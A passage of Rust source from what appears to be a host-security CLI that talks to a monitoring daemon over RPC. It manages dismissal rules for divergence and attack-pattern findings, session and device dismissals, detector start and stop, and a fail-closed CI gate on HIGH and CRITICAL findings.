        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_engine_status_pretty(&result, "divergence status"),
        Err(e) => {
            eprintln!("Error getting divergence status: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_divergence_get_verdict() -> i32 {
    match rpc_get_divergence_verdict(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_json_pretty(&result, "divergence verdict"),
        Err(e) => {
            eprintln!("Error getting divergence verdict: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_divergence_get_history(limit: usize) -> i32 {
    match rpc_get_divergence_history(
        limit,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_json_pretty(&result, "divergence history"),
        Err(e) => {
            eprintln!("Error getting divergence history: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

/// The daemon's current findings for one dismissal domain and the field that
/// lists them: the attack-pattern report's `findings`, the divergence
/// verdict's `evidence`. `None` when the daemon cannot be read.
fn current_findings_report(domain: &str) -> Option<(serde_json::Value, &'static str)> {
    let (raw, list_field) = match domain {
        "vulnerability" => (
            rpc_get_attack_pattern_findings(
                &EDAMAME_CA_PEM,
                &EDAMAME_CLIENT_PEM,
                &EDAMAME_CLIENT_KEY,
                &EDAMAME_TARGET,
            )
            .ok()?,
            "findings",
        ),
        "divergence" => (
            rpc_get_divergence_verdict(
                &EDAMAME_CA_PEM,
                &EDAMAME_CLIENT_PEM,
                &EDAMAME_CLIENT_KEY,
                &EDAMAME_TARGET,
            )
            .ok()?,
            "evidence",
        ),
        _ => return None,
    };
    serde_json::from_str(&raw)
        .ok()
        .map(|report| (report, list_field))
}

/// Whether `finding_key` is listed CRITICAL and not dismissed in `report`.
/// A key the report does not list is not known to be CRITICAL.
fn critical_finding_still_visible(
    report: &serde_json::Value,
    list_field: &str,
    finding_key: &str,
) -> bool {
    report
        .get(list_field)
        .and_then(|list| list.as_array())
        .and_then(|list| {
            list.iter().find(|finding| {
                finding.get("finding_key").and_then(|key| key.as_str()) == Some(finding_key)
            })
        })
        .is_some_and(|finding| {
            finding
                .get("severity")
                .and_then(|severity| severity.as_str())
                .is_some_and(|severity| severity.eq_ignore_ascii_case("critical"))
                && !finding
                    .get("dismissed")
                    .and_then(|dismissed| dismissed.as_bool())
                    .unwrap_or(false)
        })
}

/// Dismiss one finding by key on either plane.
///
/// Since core 2.0.0 the per-key `dismiss_*` RPCs are gone: a dismissal is a
/// dismissal rule, and a one-off dismissal is a `Finding`-scope rule created
/// through `agentic_dismiss_with_scope`. The subcommand keeps its name so
/// existing operator scripts still work. It sends no severity ceiling, so the
/// rule is `high_and_below` and never hides a CRITICAL finding: that takes a
/// `critical_capable` rule with a reason (`agentic-dismiss-with-scope`).
fn finding_dismiss(domain: &str, finding_key: String, what: &str) -> i32 {
    let finding_key = finding_key.trim().to_string();
    if finding_key.is_empty() {
        eprintln!("Finding key cannot be empty");
        return ERROR_CODE_PARAM;
    }
    let request = serde_json::json!({
        "domain": domain,
        "scope": "finding",
        "finding_key": finding_key,
    })
    .to_string();
    match rpc_agentic_dismiss_with_scope(
        request,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => {
            let json: serde_json::Value = match serde_json::from_str(&result) {
                Ok(v) => v,
                Err(e) => {
                    eprintln!("Error parsing dismiss result: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            };
            if json["success"].as_bool().unwrap_or(false) {
                let still_visible =
                    current_findings_report(domain).is_some_and(|(report, list_field)| {
                        critical_finding_still_visible(&report, list_field, &finding_key)
                    });
                if still_visible {
                    println!(
                        "{} {} is CRITICAL and stays visible: a CRITICAL finding is only hidden by a critical_capable rule with a reason:",
                        what, finding_key
                    );
                    println!(
                        "  edamame_posture agentic-dismiss-with-scope '{}'",
                        serde_json::json!({
                            "domain": domain,
                            "scope": "finding",
                            "finding_key": finding_key,
                            "severity_ceiling": "critical_capable",
                            "reason": "<why this finding is expected>",
                        })
                    );
                } else {
                    println!("{} dismissed.", what);
                }
                0
            } else {
                eprintln!(
                    "Failed to dismiss {}: {}",
                    what.to_lowercase(),
                    json["error"].as_str().unwrap_or("Unknown")
                );
                ERROR_CODE_SERVER_ERROR
            }
        }
        Err(e) => {
            eprintln!("Error dismissing {}: {}", what.to_lowercase(), e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

/// Restore one finding by key on either plane.
///
/// Restore is rule removal since core 2.0.0: the `Finding`-scope rule(s)
/// naming this key are removed, which is exactly what a per-key dismissal
/// created. A finding quieted by a broader rule is deliberately left alone --
/// removing that rule would restore everything it covers, so it is an
/// explicit `background-agentic-remove-dismissal-rule <rule_id>` instead.
fn finding_undismiss(domain: &str, finding_key: String, what: &str) -> i32 {
    let finding_key = finding_key.trim().to_string();
    if finding_key.is_empty() {
        eprintln!("Finding key cannot be empty");
        return ERROR_CODE_PARAM;
    }
    let listed = match rpc_agentic_list_dismissal_rules(
        domain.to_string(),
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => result,
        Err(e) => {
            eprintln!("Error listing dismissal rules: {}", e);
            return ERROR_CODE_SERVER_ERROR;
        }
    };
    let json: serde_json::Value = match serde_json::from_str(&listed) {
        Ok(v) => v,
        Err(e) => {
            eprintln!("Error parsing dismissal rules: {}", e);
            return ERROR_CODE_SERVER_ERROR;
        }
    };
    if !json["success"].as_bool().unwrap_or(false) {
        eprintln!(
            "Failed to list dismissal rules: {}",
            json["error"].as_str().unwrap_or("Unknown")
        );
        return ERROR_CODE_SERVER_ERROR;
    }
    let covering: Vec<String> = json["rules"]
        .as_array()
        .map(|rules| {
            rules
                .iter()
                .filter(|rule| {
                    rule["scope"].as_str() == Some("finding")
                        && rule["matcher"]["finding_key"].as_str() == Some(finding_key.as_str())
                })
                .filter_map(|rule| rule["id"].as_str().map(str::to_string))
                .collect()
        })
        .unwrap_or_default();
    if covering.is_empty() {
        let broader: Vec<String> = json["rules"]
            .as_array()
            .map(|rules| {
                rules
                    .iter()
                    .filter(|rule| {
                        rule["source_finding_key"].as_str() == Some(finding_key.as_str())
                    })
                    .filter_map(|rule| {
                        Some(format!(
                            "{} ({})",
                            rule["id"].as_str()?,
                            rule["scope"].as_str().unwrap_or("?")
                        ))
                    })
                    .collect()
            })
            .unwrap_or_default();
        if broader.is_empty() {
            println!(
                "{} is not dismissed by a per-finding rule; nothing to restore.",
                what
            );
        } else {
            eprintln!(
                "{} is covered by a broader rule, which would restore everything it covers: {}. \
                 Remove it explicitly with background-agentic-remove-dismissal-rule <rule_id>.",
                what,
                broader.join(", ")
            );
        }
        return 0;
    }
    for rule_id in &covering {
        match rpc_agentic_remove_dismissal_rule(
            rule_id.clone(),
            &EDAMAME_CA_PEM,
            &EDAMAME_CLIENT_PEM,
            &EDAMAME_CLIENT_KEY,
            &EDAMAME_TARGET,
        ) {
            Ok(result) => {
                let removed: serde_json::Value = serde_json::from_str(&result).unwrap_or_default();
                if !removed["success"].as_bool().unwrap_or(false) {
                    eprintln!(
                        "Failed to remove dismissal rule {}: {}",
                        rule_id,
                        removed["error"].as_str().unwrap_or("Unknown")
                    );
                    return ERROR_CODE_SERVER_ERROR;
                }
            }
            Err(e) => {
                eprintln!("Error removing dismissal rule {}: {}", rule_id, e);
                return ERROR_CODE_SERVER_ERROR;
            }
        }
    }
    println!("{} restored (removed rule {}).", what, covering.join(", "));
    0
}

pub fn background_divergence_dismiss(finding_key: String) -> i32 {
    finding_dismiss("divergence", finding_key, "Divergence evidence")
}

pub fn background_divergence_undismiss(finding_key: String) -> i32 {
    finding_undismiss("divergence", finding_key, "Divergence evidence")
}

pub fn background_attack_pattern_dismiss(finding_key: String) -> i32 {
    finding_dismiss("vulnerability", finding_key, "Attack-pattern finding")
}

pub fn background_attack_pattern_undismiss(finding_key: String) -> i32 {
    finding_undismiss("vulnerability", finding_key, "Attack-pattern finding")
}

/// `dismiss-session` / `dismiss-session-process`: a `Session`-domain rule the
/// daemon builds from the session it captured. The RPC answers nothing, and
/// the daemon only logs a UID it does not hold (or, for the process scope, a
/// session without a process), so both are checked here first.
fn dismiss_session_on_daemon(uid: String, process_scope: bool) -> i32 {
    let uid = uid.trim().to_string();
    if uid.is_empty() {
        eprintln!("Session UID cannot be empty");
        return ERROR_CODE_PARAM;
    }
    let session = match rpc_get_session_by_uid(
        uid.clone(),
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(Some(session)) => session,
        Ok(None) => {
            eprintln!("Session {} not found in the daemon's capture", uid);
            return ERROR_CODE_PARAM;
        }
        Err(e) => {
            eprintln!("Error looking up session {}: {}", uid, e);
            return ERROR_CODE_SERVER_ERROR;
        }
    };

    if !process_scope {
        return match rpc_add_dismiss_rule_from_session(
            uid.clone(),
            &EDAMAME_CA_PEM,
            &EDAMAME_CLIENT_PEM,
            &EDAMAME_CLIENT_KEY,
            &EDAMAME_TARGET,
        ) {
            Ok(()) => {
                println!("Dismissed session {}", uid);
                0
            }
            Err(e) => {
                eprintln!("Error dismissing session {}: {}", uid, e);
                ERROR_CODE_SERVER_ERROR
            }
        };
    }

    let Some(process_name) = session
        .l7
        .as_ref()
        .map(|l7| l7.process_name.trim().to_string())
        .filter(|name| !name.is_empty())
    else {
        eprintln!(
            "Session {} has no process attribution; dismiss the session instead",
            uid
        );
        return ERROR_CODE_PARAM;
    };
    match rpc_add_dismiss_rule_from_process(
        uid.clone(),
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(()) => {
            println!(
                "Dismissed future sessions for process {} (session {})",
                process_name, uid
            );
            0
        }
        Err(e) => {
            eprintln!(
                "Error dismissing sessions for process {}: {}",
                process_name, e
            );
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_dismiss_session(uid: String) -> i32 {
    dismiss_session_on_daemon(uid, false)
}

pub fn background_dismiss_session_process(uid: String) -> i32 {
    dismiss_session_on_daemon(uid, true)
}

/// The device the daemon's LAN scan holds at `ip_address`. The device
/// dismissals answer nothing and the daemon only logs an unknown device or
/// port, so the dismiss commands look it up first. `Err` is the exit code.
fn device_on_daemon(ip_address: &str) -> Result<DeviceInfoAPI, i32> {
    if ip_address.parse::<std::net::IpAddr>().is_err() {
        eprintln!("Invalid IP address: {}", ip_address);
        return Err(ERROR_CODE_PARAM);
    }
    match rpc_get_device_by_ip(
        ip_address.to_string(),
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(Some(device)) => Ok(device),
        Ok(None) => {
            eprintln!("Device {} not found in the daemon's LAN scan", ip_address);
            Err(ERROR_CODE_PARAM)
        }
        Err(e) => {
            eprintln!("Error looking up device {}: {}", ip_address, e);
            Err(ERROR_CODE_SERVER_ERROR)
        }
    }
}

pub fn background_dismiss_device(ip_address: String) -> i32 {
    if let Err(code) = device_on_daemon(&ip_address) {
        return code;
    }
    match rpc_dismiss_all_device_ports(
        ip_address.clone(),
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(()) => {
            println!("Dismissed device {} (all ports)", ip_address);
            0
        }
        Err(e) => {
            eprintln!("Error dismissing device {}: {}", ip_address, e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_dismiss_device_port(ip_address: String, port: u16) -> i32 {
    let device = match device_on_daemon(&ip_address) {
        Ok(device) => device,
        Err(code) => return code,
    };
    if !device.open_ports.iter().any(|open| open.port == port) {
        eprintln!(
            "Port {} is not an open port of device {} in the daemon's LAN scan",
            port, ip_address
        );
        return ERROR_CODE_PARAM;
    }
    match rpc_dismiss_device_port(
        ip_address.clone(),
        port,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(()) => {
            println!("Dismissed port {} on {}", port, ip_address);
            0
        }
        Err(e) => {
            eprintln!("Error dismissing port {} on {}: {}", port, ip_address, e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_divergence_reset_suppressions() -> i32 {
    match rpc_reset_divergence_suppressions(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => {
            let json: serde_json::Value = match serde_json::from_str(&result) {
                Ok(v) => v,
                Err(e) => {
                    eprintln!("Error parsing reset result: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            };
            if json["success"].as_bool().unwrap_or(false) {
                println!("Divergence suppressions reset.");
                0
            } else {
                eprintln!(
                    "Failed to reset divergence suppressions: {}",
                    json["error"].as_str().unwrap_or("Unknown")
                );
                ERROR_CODE_SERVER_ERROR
            }
        }
        Err(e) => {
            eprintln!("Error resetting divergence suppressions: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

// ============================================================================
// Vulnerability Detector (model-independent heuristic checks)
// ============================================================================

/// A detector status whose latest tick was withheld: raw candidates existed
/// and the LLM adjudicator did not answer (`error`) or is not configured
/// (`unavailable`). Daemons older than the field never report either value.
pub fn adjudication_is_withheld(status: &serde_json::Value) -> bool {
    matches!(
        status
            .get("adjudication_status")
            .and_then(|value| value.as_str()),
        Some("error") | Some("unavailable")
    )
}

/// Why `--fail-on-findings` must not read this detector status as clean,
/// before any finding is counted: zero findings from a detector that is off
/// (core 2.0 keeps it off until an operator turns it on) or from a loop
/// nobody drives certify nothing. A withheld tick is judged by the callers,
/// which wait for it. Shared by `attack-pattern-status` and the daemon's
/// live gate.
pub fn attack_pattern_gate_refusal(status: &serde_json::Value) -> Option<String> {
    if !status
        .get("running")
        .and_then(|value| value.as_bool())
        .unwrap_or(false)
    {
        return Some(
            "Attack pattern detector is not running: start it (attack-pattern-start, or --agentic-mode analyze|auto) before certifying findings"
                .to_string(),
        );
    }
    // A dead ticker leaves `running: true` and a frozen `last_run` behind.
    // Daemons older than the field do not emit it and are treated as live.
    if status
        .get("ticker_stalled")
        .and_then(|value| value.as_bool())
        .unwrap_or(false)
    {
        return Some(format!(
            "Attack pattern detector loop is stalled (last iteration: {}): its runs hang, or are cut off because they take too long; refusing to certify zero findings",
            status
                .get("ticker_last_tick_at")
                .and_then(|value| value.as_str())
                .unwrap_or("unknown")
        ));
    }
    None
}

/// `--agentic-mode off`: the agentic-protection switch off (the Assistant,
/// attack pattern detection and divergence detection). Only the daemon
/// process calls it (`background_process`), before it starts its capture,
/// so it calls its own core in process: the RPC server the core spawns at
/// start may not listen yet at that point, and the call is the same
/// `agentic_set_protection` either way. `disabled` never calls this: it
/// leaves the persisted state as the operator last set it.
pub fn background_turn_agentic_protection_off() -> bool {
    let reply = agentic_set_protection(false);
    let ok = serde_json::from_str::<serde_json::Value>(&reply)
        .ok()
        .and_then(|value| value.get("success").and_then(|ok| ok.as_bool()))
        .unwrap_or(false);
    if ok {
        info!("AI Assistant: agentic protection off (Assistant, attack pattern detection, divergence detection)");
    } else {
        error!(
            "AI Assistant: failed to turn agentic protection off: {}",
            reply
        );
    }
    ok
}

/// Pin both engines to `llm` when their adjudication setting is still the
/// core's `auto` default. The daemon calls this in-process when
/// `--agentic-mode` asked for the LLM: strict `llm` (withhold a tick the
/// model did not answer) is what a gate wants, and `auto` would resolve to
/// `advisory` with the same credentials. An explicit pin -- a previous
/// `vulnerability-adjudication-mode` / `divergence-adjudication-mode`
/// command -- is left alone. Daemons built before `adjudication_auto`
/// existed report no such field and are left alone too.
pub fn pin_llm_adjudication_when_auto() {
    // This runs inside the daemon: `background_process` is the
    // `background-process` child that `background-start` spawns, and the
    // launcher exits once it has. Status and mode still go over RPC, to the
    // daemon's own endpoint, so the call reaches the daemon from any process;
    // the in-process `get_*_status()` / `set_*_mode()` twins touch only the
    // calling process's core.
    let is_auto = |status: &str| {
        serde_json::from_str::<serde_json::Value>(status)
            .ok()
            .and_then(|value| {
                value
                    .get("adjudication_auto")
                    .and_then(|auto| auto.as_bool())
            })
            .unwrap_or(false)
    };
    match rpc_get_attack_pattern_detector_status(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(status) if is_auto(&status) => match rpc_set_attack_pattern_adjudication_mode(
            "llm".to_string(),
            &EDAMAME_CA_PEM,
            &EDAMAME_CLIENT_PEM,
            &EDAMAME_CLIENT_KEY,
            &EDAMAME_TARGET,
        ) {
            Ok(_) => info!(
                "Attack pattern detector adjudication pinned to llm (was auto; --agentic-mode asked for the LLM)"
            ),
            Err(e) => warn!(
                "Failed to pin the attack pattern detector adjudication to llm: {}",
                e
            ),
        },
        Ok(_) => {}
        Err(e) => warn!(
            "Could not read the attack pattern detector status to pin llm adjudication: {}",
            e
        ),
    }
    match rpc_get_divergence_engine_status(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(status) if is_auto(&status) => match rpc_set_divergence_adjudication_mode(
            "llm".to_string(),
            &EDAMAME_CA_PEM,
            &EDAMAME_CLIENT_PEM,
            &EDAMAME_CLIENT_KEY,
            &EDAMAME_TARGET,
        ) {
            Ok(_) => info!(
                "Divergence engine adjudication pinned to llm (was auto; --agentic-mode asked for the LLM)"
            ),
            Err(e) => warn!(
                "Failed to pin the divergence engine adjudication to llm: {}",
                e
            ),
        },
        Ok(_) => {}
        Err(e) => warn!(
            "Could not read the divergence engine status to pin llm adjudication: {}",
            e
        ),
    }
}

/// Set the attack pattern detector's adjudication mode on the running daemon (operator plane).
pub fn background_attack_pattern_adjudication_mode(mode: &str) -> i32 {
    match rpc_set_attack_pattern_adjudication_mode(
        mode.to_string(),
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => match serde_json::from_str::<serde_json::Value>(&result) {
            Ok(json) if json["success"].as_bool().unwrap_or(false) => {
                println!(
                    "Attack pattern detector adjudication mode set to {}.",
                    json["mode"].as_str().unwrap_or(mode)
                );
                0
            }
            Ok(json) => {
                eprintln!(
                    "Failed to set adjudication mode: {}",
                    json["error"].as_str().unwrap_or("Unknown")
                );
                ERROR_CODE_PARAM
            }
            Err(e) => {
                eprintln!("Error parsing result: {}", e);
                ERROR_CODE_SERVER_ERROR
            }
        },
        Err(e) => {
            eprintln!("Error setting adjudication mode: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_attack_pattern_start(interval_secs: u64) -> i32 {
    match rpc_start_attack_pattern_detector(
        true,
        interval_secs,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => {
            let json: serde_json::Value = match serde_json::from_str(&result) {
                Ok(v) => v,
                Err(e) => {
                    eprintln!("Error parsing start result: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            };

            if json["success"].as_bool().unwrap_or(false) {
                println!(
                    "Vulnerability detector started (interval={}s).",
                    interval_secs
                );
                0
            } else {
                eprintln!(
                    "Failed to start vulnerability detector: {}",
                    json["error"].as_str().unwrap_or("Unknown")
                );
                ERROR_CODE_SERVER_ERROR
            }
        }
        Err(e) => {
            eprintln!("Error starting vulnerability detector: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_attack_pattern_stop() -> i32 {
    match rpc_start_attack_pattern_detector(
        false,
        0,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => {
            let json: serde_json::Value = match serde_json::from_str(&result) {
                Ok(v) => v,
                Err(e) => {
                    eprintln!("Error parsing stop result: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            };

            if json["success"].as_bool().unwrap_or(false) {
                println!("Vulnerability detector stopped.");
                0
            } else {
                eprintln!(
                    "Failed to stop vulnerability detector: {}",
                    json["error"].as_str().unwrap_or("Unknown")
                );
                ERROR_CODE_SERVER_ERROR
            }
        }
        Err(e) => {
            eprintln!("Error stopping vulnerability detector: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

/// Dump active runtime vulnerability findings as JSON.
///
/// Calls the `get_attack_pattern_findings` RPC on the running daemon and
/// pretty-prints the report (which includes per-finding `finding_key`,
/// `check`, `severity`, `description`, `process_*`, `destination_*`,
/// `open_files`, and `detection_basis`). When `--active-only` is set,
/// the output is filtered to non-dismissed findings only.
///
/// Exit codes:
///   0 -- printed report (zero or more findings)
///   ERROR_CODE_SERVER_ERROR -- RPC failed or response was unparseable
pub fn background_attack_pattern_findings(active_only: bool) -> i32 {
    match rpc_get_attack_pattern_findings(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => {
            // The RPC returns a JSON-encoded string (the inner value is
            // already a JSON object with `findings` etc.). Parse it once
            // so we can pretty-print and optionally filter.
            let inner: serde_json::Value = match serde_json::from_str(&result) {
                Ok(v) => v,
                Err(e) => {
                    eprintln!(
                        "Error parsing vulnerability findings JSON: {} -- raw: {}",
                        e,
                        raw_for_print(&result)
                    );
                    return ERROR_CODE_SERVER_ERROR;
                }
            };

            let mut report = inner;
            if active_only {
                if let Some(findings) = report.get_mut("findings").and_then(|f| f.as_array_mut()) {
                    findings.retain(|finding| {
                        !finding
                            .get("dismissed")
                            .and_then(|d| d.as_bool())
                            .unwrap_or(false)
                    });
                }
            }

            match serde_json::to_string_pretty(&for_print(report)) {
                Ok(pretty) => println!("{}", pretty),
                Err(e) => {
                    eprintln!("Error formatting vulnerability findings JSON: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            }
            0
        }
        Err(e) => {
            eprintln!("Error getting vulnerability findings: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

/// `attack-pattern-status [--fail-on-findings [--since <RFC 3339>]]`.
///
/// With `since`, the gate fails only on active HIGH/CRITICAL findings first
/// seen at or after it (a CI job's start): on a persistent runner an older
/// finding was left by an earlier job. Older findings are printed as warnings
/// with their first-seen time; nothing is dismissed. Liveness refusals and a
/// withheld adjudication fail whatever the age of the findings.
///
/// Exit codes:
///   0 -- no active HIGH/CRITICAL finding in scope (or no gate asked)
///   ERROR_CODE_MISMATCH -- active HIGH/CRITICAL findings in scope
///   ERROR_CODE_SERVER_ERROR -- detector off, stalled or withheld; RPC failed
pub fn background_attack_pattern_status(
    fail_on_findings: bool,
    since: Option<crate::gate_scope::UtcTime>,
) -> i32 {
    match rpc_get_attack_pattern_detector_status(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => {
            let json_value: serde_json::Value = match serde_json::from_str(&result) {
                Ok(value) => value,
                Err(e) => {
                    eprintln!("Error parsing vulnerability detector status JSON: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            };

            match serde_json::to_string_pretty(&for_print(without_local_counts(json_value.clone())))
            {
                Ok(pretty_json) => println!("{}", pretty_json),
                Err(e) => {
                    eprintln!("Error formatting vulnerability detector status JSON: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            }

            if fail_on_findings {
                // Liveness first: the detector must be on and its loop driven.
                if let Some(refusal) = attack_pattern_gate_refusal(&json_value) {
                    eprintln!("{}", refusal);
                    return ERROR_CODE_SERVER_ERROR;
                }
                // G-46 (decided 2026-09-13): in `llm` adjudication mode a tick
                // the LLM did not answer is withheld -- the latest report is
                // empty and reads exactly like a clean host. Wait for the
                // adjudicator to answer, up to one detector interval with a
                // 120 s floor (the LLM client timeout), then fail closed. A
                // Portal blip is absorbed; an outage is a red gate, never a
                // silently green one. `advisory` / `deterministic` never
                // withhold, so they never enter this loop.
                let mut json_value = json_value;
                let budget_secs = json_value
                    .get("interval_secs")
                    .and_then(|value| value.as_u64())
                    .unwrap_or(60)
                    .max(120);
                let mut waited_secs = 0u64;
                while adjudication_is_withheld(&json_value) && waited_secs < budget_secs {
                    if waited_secs == 0 {
                        eprintln!(
                            "Attack pattern detector: latest tick withheld (adjudication_status={}); waiting up to {}s for the LLM adjudicator...",
                            json_value["adjudication_status"].as_str().unwrap_or("?"),
                            budget_secs
                        );
                    }
                    std::thread::sleep(std::time::Duration::from_secs(5));
                    waited_secs += 5;
                    match rpc_get_attack_pattern_detector_status(
                        &EDAMAME_CA_PEM,
                        &EDAMAME_CLIENT_PEM,
                        &EDAMAME_CLIENT_KEY,
                        &EDAMAME_TARGET,
                    ) {
                        Ok(refreshed) => {
                            match serde_json::from_str::<serde_json::Value>(&refreshed) {
                                Ok(value) => json_value = value,
                                Err(_) => break,
                            }
                        }
                        Err(_) => break,
                    }
                }
                if adjudication_is_withheld(&json_value) {
                    eprintln!(
                        "Attack pattern detector: adjudication still withheld after {}s (adjudication_status={}, raw_candidate_count={}); refusing to certify zero findings",
                        waited_secs,
                        json_value["adjudication_status"].as_str().unwrap_or("?"),
                        json_value["raw_candidate_count"].as_u64().unwrap_or(0)
                    );
                    return ERROR_CODE_SERVER_ERROR;
                }
                // Prefer `active_alertable_findings` (HIGH/CRITICAL only)
                // when the daemon exposes it. LOW severity findings
                // (e.g. ambient `spawned_from_tmp` signals from CI
                // bootstrappers like `rustup-init` or `cargo install`)
                // appear in the dashboard for visibility but should not
                // by themselves fail the gate. Older daemons that do
                // not yet emit this field fall back to the raw
                // `active_findings` total so the gate keeps working
                // during a rolling upgrade.
                let alertable_findings = json_value
                    .get("active_alertable_findings")
                    .and_then(|value| value.as_u64());
                let active_findings = alertable_findings.unwrap_or_else(|| {
                    json_value
                        .get("active_findings")
                        .and_then(|value| value.as_u64())
                        .unwrap_or(0)
                });
                if active_findings > 0 {
                    match since {
                        Some(since) if alertable_findings.is_some() => {
                            return attack_pattern_gate_since(active_findings, since);
                        }
                        Some(_) => eprintln!(
                            "The daemon predates per-finding first-detection times: --since cannot scope the gate, every active finding counts."
                        ),
                        None => {}
                    }
                    eprintln!(
                        "Active vulnerability findings detected: {} ({})",
                        active_findings,
                        if alertable_findings.is_some() {
                            "HIGH/CRITICAL severity"
                        } else {
                            "all severities (legacy daemon)"
                        }
                    );
                    return ERROR_CODE_MISMATCH;
                }
            }

            0
        }
        Err(e) => {
            eprintln!("Error getting vulnerability detector status: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

/// The `--since` gate once the detector reports `status_count` active
/// HIGH/CRITICAL findings: fail only on those first seen at or after `since`.
/// Whatever cannot be told apart (the listing fails, or lists none of the
/// findings the status counts) counts, as it would without `--since`.
fn attack_pattern_gate_since(status_count: u64, since: crate::gate_scope::UtcTime) -> i32 {
    let since_text = since.to_rfc3339();
    let every_finding_counts = |why: String| -> i32 {
        eprintln!("{}; every active finding counts.", why);
        eprintln!(
            "Active vulnerability findings detected: {} (HIGH/CRITICAL severity)",
            status_count
        );
        ERROR_CODE_MISMATCH
    };
    let listing = match rpc_get_attack_pattern_findings(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(listing) => listing,
        Err(e) => {
            let reason = format!(
                "Could not list the findings to tell those first seen since {} from older ones ({})",
                since_text, e
            );
            return every_finding_counts(reason);
        }
    };
    let scoped = match crate::gate_scope::scope_findings(&listing, since) {
        Some(scoped) if scoped.alertable() > 0 => scoped,
        Some(_) => {
            return every_finding_counts(format!(
                "The detector reports {} active HIGH/CRITICAL finding(s) but the listing shows none to tell those first seen since {} from older ones",
                status_count, since_text
            ))
        }
        None => {
            return every_finding_counts(format!(
                "The findings listing is unreadable, so those first seen since {} cannot be told from older ones",
                since_text
            ))
        }
    };

    for older in &scoped.older {
        eprintln!(
            "WARNING: attack pattern finding from before {}: {}. It does not fail this gate and stays in the history: triage it and dismiss it if it is benign.",
            since_text,
            older.describe()
        );
    }
    let undated = scoped.undated();
    if undated > 0 {
        eprintln!(
            "{} active HIGH/CRITICAL finding(s) carry no first-detection time (a daemon older than edamame_posture 2.0.3): they count.",
            undated
        );
    }
    if !scoped.current.is_empty() {
        for current in &scoped.current {
            eprintln!("  {}", current.describe());
        }
        eprintln!(
            "Active vulnerability findings detected: {} (HIGH/CRITICAL severity, first seen since {}); {} older finding(s) reported as warnings",
            scoped.current.len(),
            since_text,
            scoped.older.len()
        );
        return ERROR_CODE_MISMATCH;
    }
    eprintln!(
        "All {} active HIGH/CRITICAL finding(s) were first seen before {}: reported as warnings, not failing this gate. The finding history is unchanged.",
        scoped.older.len(),
        since_text
    );
    0
}

/// Dump the `VulnerabilityDebugTrace` JSON for a past attack pattern report.
///
/// Calls `get_attack_pattern_debug_trace(report_id)` on the running daemon and
/// pretty-prints the trace (`input_slices`, `deterministic_findings`,
